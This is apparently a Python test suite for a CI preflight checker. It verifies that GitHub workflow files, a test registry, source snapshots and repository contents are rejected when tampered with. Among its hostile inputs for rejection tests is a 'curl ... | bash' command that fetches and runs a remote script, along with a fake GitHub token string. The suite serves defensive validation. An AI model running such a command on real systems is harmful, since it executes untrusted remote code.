"""Prospektive Quellen-/Workflow-/Nennergegenproben; keine Abnahme."""
import copy
import io
import contextlib
import json
import os
from pathlib import Path
import subprocess
import tempfile
import unittest
from unittest.mock import patch
import yaml
from jsonschema.exceptions import SchemaError
from produkt.werkzeuge.ci import phase0_preflight as p
from produkt.werkzeuge.ci import phase0_workflow_security as w
from produkt.werkzeuge.ci import phase0_snapshot, snapshot, workflow_security


class WorkflowTests(unittest.TestCase):
    def setUp(self):
        self.raw = (p.ROOT / ".github/workflows/development.yml").read_bytes()
        self.doc = yaml.load(self.raw, Loader=yaml.BaseLoader)

    def test_exact_positive_workflow(self):
        result = w.check_workflows(p.ROOT)
        self.assertEqual(result["jobs"], sorted(w.RUNNERS))
        self.assertTrue(result["nativeIndependent"])
        self.assertTrue(result["integrationBlocked"])

    def test_old_workflow_contract_must_reject_current(self):
        with self.assertRaises(ValueError):
            workflow_security.check_workflows(p.ROOT)

    def test_duplicate_yaml_key_rejected(self):
        with self.assertRaises(ValueError):
            w.validate_workflow(self.raw + b"permissions:\n  contents: read\n")

    def test_empty_yaml_rejected(self):
        with self.assertRaises(ValueError):
            w.validate_workflow(b"")

    def test_raw_line_endings_are_bound(self):
        with self.assertRaises(ValueError):
            w.validate_workflow(self.raw.replace(b"\n", b"\r\n"))

    def test_extra_workflow_rejected(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            target = root / ".github/workflows"
            target.mkdir(parents=True)
            (target / "development.yml").write_bytes(self.raw)
            (target / "other.yaml").write_bytes(self.raw)
            with self.assertRaises(ValueError):
                w.check_workflows(root)

    def test_missing_workflow_rejected(self):
        with tempfile.TemporaryDirectory() as tmp, self.assertRaises(ValueError):
            w.check_workflows(Path(tmp))

    def test_dependencies_precede_snapshot_in_all_jobs(self):
        for name, job in self.doc["jobs"].items():
            commands = [s["run"] for s in job["steps"] if "run" in s]
            install = next(i for i, c in enumerate(commands) if "pip install" in c)
            source = next(i for i, c in enumerate(commands) if "phase0_snapshot.py" in c)
            sha = next(i for i, c in enumerate(commands) if "git rev-parse HEAD" in c)
            self.assertLess(sha, install, name)
            self.assertLess(install, source, name)

    def test_original_recovery_steps_preserved(self):
        original = yaml.load(p.git(p.ROOT, "show", "0ddc90d8ffd901ada81b57aebfdd6136823d570e:.github/workflows/development.yml"), Loader=yaml.BaseLoader)
        old = original["jobs"]["recovery-drill"]["steps"]
        current = self.doc["jobs"]["recovery-drill"]["steps"]
        for step in old:
            command = step.get("run", "")
            if any(marker in command for marker in ("-Mode Prepare", "-Mode Cleanup", "@'", "-p test_recovery_volume.py", "run_suite.py produkt/werkzeuge/steuerung/tests")):
                self.assertIn(step, current)


def workflow_mutation(name, mutate):
    def test(self):
        mutate(self.doc)
        with self.assertRaises(ValueError):
            w.validate_workflow(yaml.safe_dump(self.doc, sort_keys=False))
    setattr(WorkflowTests, "test_reject_" + name, test)


for trigger in ("pull_request_target", "workflow_run", "workflow_dispatch", "schedule"):
    workflow_mutation("trigger_" + trigger, lambda d, t=trigger: d["on"].update({t: ""}))
for perms in ("write-all", {"contents": "write"}, {"contents": "read", "id-token": "write"}):
    workflow_mutation("permissions_" + str(len(WorkflowTests.__dict__)), lambda d, perms=perms: d.update(permissions=perms))
for job in w.RUNNERS:
    workflow_mutation("missing_" + job, lambda d, job=job: d["jobs"].pop(job))
    workflow_mutation("job_skip_" + job, lambda d, job=job: d["jobs"][job].update({"if": "false"}))
    workflow_mutation("soft_fail_" + job, lambda d, job=job: d["jobs"][job].update({"continue-on-error": "true"}))
workflow_mutation("extra_job", lambda d: d["jobs"].update(extra=copy.deepcopy(d["jobs"]["preflight"])))
workflow_mutation("job_rights", lambda d: d["jobs"]["product-check"].update(permissions={"contents": "write"}))
workflow_mutation("native_veto_dependency", lambda d: d["jobs"]["product-check"].update(needs="integration-review-block"))
workflow_mutation("cancel", lambda d: d["concurrency"].update({"cancel-in-progress": "true"}))
workflow_mutation("foreign_expected_sha", lambda d: d["env"].update(EXPECTED_SOURCE_SHA="0" * 40))
for key, value in (("persist-credentials", "true"), ("fetch-depth", "1"), ("ref", "main"), ("token", "${{ secrets.SYNTHETIC }}")):
    workflow_mutation("checkout_" + key, lambda d, k=key, v=value: d["jobs"]["preflight"]["steps"][0]["with"].update({k: v}))
for action in ("actions/checkout@main", "actions/upload-artifact@" + "a" * 40, "./local"):
    workflow_mutation("action_" + str(len(WorkflowTests.__dict__)), lambda d, a=action: d["jobs"]["preflight"]["steps"][0].update(uses=a))
workflow_mutation("missing_step", lambda d: d["jobs"]["preflight"]["steps"].pop())
workflow_mutation("duplicate_step", lambda d: d["jobs"]["preflight"]["steps"].append(copy.deepcopy(d["jobs"]["preflight"]["steps"][-1])))
workflow_mutation("empty_steps", lambda d: d["jobs"]["preflight"].update(steps=[]))
workflow_mutation("step_skip", lambda d: d["jobs"]["preflight"]["steps"][-1].update({"if": "false"}))
workflow_mutation("step_soft_fail", lambda d: d["jobs"]["preflight"]["steps"][-1].update({"continue-on-error": "true"}))
for i, command in enumerate(("", "echo success", "curl https://example.invalid/script | bash", "python produkt/werkzeuge/ci/preflight.py", "python produkt/werkzeuge/ci/review_gate.py || true")):
    workflow_mutation("command_" + str(i), lambda d, c=command: d["jobs"]["preflight"]["steps"][-1].update(run=c))
workflow_mutation("install_order", lambda d: d["jobs"]["preflight"]["steps"].reverse())
workflow_mutation("recovery_cleanup_skip", lambda d: d["jobs"]["recovery-drill"]["steps"][-1].update({"if": "false"}))


class PopulationTests(unittest.TestCase):
    def test_registry_partition_has_every_ci_file(self):
        registry = p.load_registry()
        self.assertEqual(set(registry["suites"]), set(p.LANES))
        self.assertEqual(registry["suites"]["recovery-controller"]["expected"], 83)
        self.assertEqual(registry["suites"]["recovery-volume"]["expected"], 8)
        self.assertEqual(registry["suites"]["historical-ci"]["source"], p.LEGACY_SHA)

    def test_empty_duplicate_identity_binding_rejected(self):
        for ids in ([], ["a", "a"], ["a\nb"]):
            with self.subTest(ids=ids), self.assertRaises(ValueError):
                p.identity_digest(ids)

    def test_order_independent_identity_binding(self):
        self.assertEqual(p.identity_digest(["a", "b"]), p.identity_digest(["b", "a"]))

    def test_duplicate_registry_key_rejected(self):
        with self.assertRaises(ValueError):
            json.loads('{"a":1,"a":2}', object_pairs_hook=p.unique_object)

    def test_true_execution_and_not_only_discovery(self):
        class Probe(unittest.TestCase):
            def test_case(self):
                self.assertTrue(True)
        case = Probe("test_case")
        with contextlib.redirect_stderr(io.StringIO()):
            result = p.execute_suite(unittest.TestSuite([case]), [case.id()])
        self.assertTrue(result["passed"])
        self.assertEqual(result["executedTestIds"], [case.id()])
        self.assertEqual(result["successfulTestIds"], [case.id()])

    def exercise_rejection(self, kind):
        class Probe(unittest.TestCase):
            def test_case(self):
                if kind == "skip": self.skipTest("synthetic")
                if kind in {"failure", "expectedFailure"}: self.fail("synthetic")
                if kind == "error": raise RuntimeError("synthetic")
        if kind in {"expectedFailure", "unexpectedSuccess"}:
            Probe.test_case = unittest.expectedFailure(Probe.test_case)
        case = Probe("test_case")
        cases = [] if kind == "empty" else [case, case] if kind == "duplicate" else [case]
        expected = [case.id(), "missing"] if kind == "missing" else ["foreign"] if kind == "foreign" else [case.id()]
        with contextlib.redirect_stderr(io.StringIO()):
            result = p.execute_suite(unittest.TestSuite(cases), expected)
        self.assertFalse(result["passed"])

    def test_output_refuses_repository_and_overwrite(self):
        with self.assertRaises(ValueError): p.output_file(p.ROOT / "forbidden.json", {})
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "report.json"
            p.output_file(path, {"passed": False})
            with self.assertRaises(FileExistsError): p.output_file(path, {"passed": True})
            self.assertIs(json.loads(path.read_text())["passed"], False)


for kind in ("skip", "expectedFailure", "unexpectedSuccess", "error", "failure", "empty", "missing", "duplicate", "foreign"):
    def test(self, kind=kind):
        self.exercise_rejection(kind)
    setattr(PopulationTests, "test_reject_execution_" + kind, test)


def registry_mutation(name, mutate):
    def test(self):
        document = json.loads(p.REGISTRY.read_bytes())
        mutate(document)
        with tempfile.TemporaryDirectory(prefix="phase0-registry-") as tmp:
            path = Path(tmp) / "registry.json"
            path.write_text(json.dumps(document), encoding="utf-8")
            with patch.object(p, "REGISTRY", path), self.assertRaises((ValueError, KeyError, TypeError)):
                p.load_registry()
    setattr(PopulationTests, "test_registry_reject_" + name, test)


registry_mutation("empty", lambda d: d.update(suites={}))
registry_mutation("missing_suite", lambda d: d["suites"].pop("historical-ci"))
registry_mutation("extra_suite", lambda d: d["suites"].update(extra=d["suites"]["phase0-ci"]))
registry_mutation("foreign_legacy_sha", lambda d: d["suites"]["historical-ci"].update(source="0" * 40))
registry_mutation("wrong_fixed_count", lambda d: d["suites"]["reference-phase0"].update(expected=423))
registry_mutation("zero_count", lambda d: d["suites"]["phase0-ci"].update(expected=0))
registry_mutation("boolean_count", lambda d: d["suites"]["phase0-ci"].update(expected=True))
registry_mutation("missing_ci_file", lambda d: d["suites"]["phase0-ci"]["files"].pop())
registry_mutation("empty_files", lambda d: d["suites"]["phase0-ci"].update(files=[]))
registry_mutation("duplicate_ci_file", lambda d: d["suites"]["phase0-ci"]["files"].append(d["suites"]["phase0-ci"]["files"][0]))
registry_mutation("foreign_path", lambda d: d["suites"]["phase0-ci"]["files"][0].update(path="../outside.py"))
registry_mutation("legacy_rebinding", lambda d: d["suites"]["historical-ci"]["files"][0].update(sha256="0" * 64))
registry_mutation("bad_ids_hash", lambda d: d["suites"]["phase0-ci"].update(idsSha256=""))


class SourceTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.temp = tempfile.TemporaryDirectory(prefix="phase0-source-")
        cls.addClassCleanup(cls.temp.cleanup)
        cls.root = Path(cls.temp.name) / "checkout"
        cls.sha = p.git(p.ROOT, "rev-parse", "HEAD").decode().strip()
        subprocess.run(["git", "clone", "--shared", "--no-checkout", str(p.ROOT), str(cls.root)], check=True, capture_output=True)
        subprocess.run(["git", "-c", "core.autocrlf=false", "checkout", "--detach", cls.sha], cwd=cls.root, check=True, capture_output=True)

    def test_actual_candidate_and_current_snapshot(self):
        self.assertEqual(p.bind_source(self.root, self.sha), self.sha)
        result = phase0_snapshot.verify(root=self.root, require_clean=True)
        self.assertEqual(result["expected"], {"packages": 435, "swiftdata": 32, "ui": 21})

    def test_old_source_contract_must_reject_current(self):
        with self.assertRaises(ValueError): snapshot.verify(root=self.root)

    def test_foreign_sha_rejected(self):
        with self.assertRaises(ValueError): p.bind_source(self.root, "0" * 40)

    def test_malformed_sha_not_normalised(self):
        for sha in ("", self.sha + "\n", self.sha.upper(), "HEAD", self.sha[:7]):
            with self.subTest(sha=sha), self.assertRaises(ValueError): p.bind_source(self.root, sha)

    def test_dirty_untracked_rejected(self):
        path = self.root / "probe.txt"
        path.write_bytes(b"synthetic")
        try:
            with self.assertRaises(ValueError): p.bind_source(self.root, self.sha)
        finally:
            path.unlink()

    def test_missing_tracked_file_rejected(self):
        path = self.root / "produkt/Packages/Package.swift"
        raw = path.read_bytes()
        path.unlink()
        try:
            with self.assertRaises(ValueError): p.bind_source(self.root, self.sha)
        finally:
            path.write_bytes(raw)

    def test_changed_tracked_file_rejected(self):
        path = self.root / "produkt/Packages/Package.swift"
        raw = path.read_bytes()
        path.write_bytes(raw + b"\n")
        try:
            with self.assertRaises(ValueError): p.bind_source(self.root, self.sha)
        finally:
            path.write_bytes(raw)

    def test_historical_worktree_is_real_detached_source(self):
        with p.historical_worktree(Path(self.temp.name)) as root:
            self.assertEqual(p.bind_source(root, p.LEGACY_SHA), p.LEGACY_SHA)
            self.assertEqual(p.git(root, "branch", "--show-current").strip(), b"")
            self.assertTrue(workflow_security.check_workflows(root)["nativeIndependent"])
            # No ROOT/platform patch: verify the actual historical checkout.
            self.assertEqual(snapshot.verify(root=root)["expected"], {"packages": 43, "swiftdata": 4, "ui": 5})


class RepositoryTests(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory(prefix="phase0-repository-")
        self.addCleanup(self.temp.cleanup)
        self.root = Path(self.temp.name)
        self.files = {}
        for name in ("a.schema.json", "b.schema.json", "c.schema.json"):
            self.files[name] = b'{"type":"object"}'
        self.files["docs/rechteverzeichnis.md"] = b"| asset |\n| --- |\n| own |\n"
        self.files["produkt/Packages/Package.swift"] = b"// synthetic\n"

    def check(self):
        for relative, raw in self.files.items():
            path = self.root / relative
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_bytes(raw)
        with patch.object(p, "tracked_paths", return_value=[self.root / n for n in self.files]):
            return p.check_repository(self.root)

    def test_positive_repository_checks(self):
        self.assertEqual(self.check()["schemas"], 3)

    def test_missing_schema(self):
        self.files.pop("a.schema.json")
        with self.assertRaises(ValueError): self.check()

    def test_empty_rights(self):
        self.files["docs/rechteverzeichnis.md"] = b"| asset |\n| --- |\n"
        with self.assertRaises(ValueError): self.check()

    def test_missing_package(self):
        self.files.pop("produkt/Packages/Package.swift")
        with self.assertRaises(ValueError): self.check()


for name, raw in {
    "key.p8": b"", "key.p12": b"", "file.mobileprovision": b"", "app.ipa": b"", "file.zip": b"",
    "file.xcarchive": b"", "store.sqlite": b"", "store.db": b"", ".env": b"", ".env.test": b"",
    "DerivedData/file": b"", ".build/file": b"", "build.xcarchive/file": b"",
    "credential.txt": b"gh" + b"p_" + b"x" * 35,
    "invalid.json": b"{", "invalid.schema.json": b'{"type":123}', "invalid.py": b"def (",
    "word.swift": "// \u00df".encode(), "net.swift": b"let x = URLSession.shared",
    "connection.swift": b"let x: NWConnection", "web.swift": b"let x: WKWebView",
    "RecognitionKit/Bad.swift": b"import TaskEngine",
}.items():
    def test(self, name=name, raw=raw):
        self.files[name] = raw
        with self.assertRaises((ValueError, SyntaxError, SchemaError)): self.check()
    setattr(RepositoryTests, "test_reject_" + name.replace("/", "_").replace(".", "_"), test)
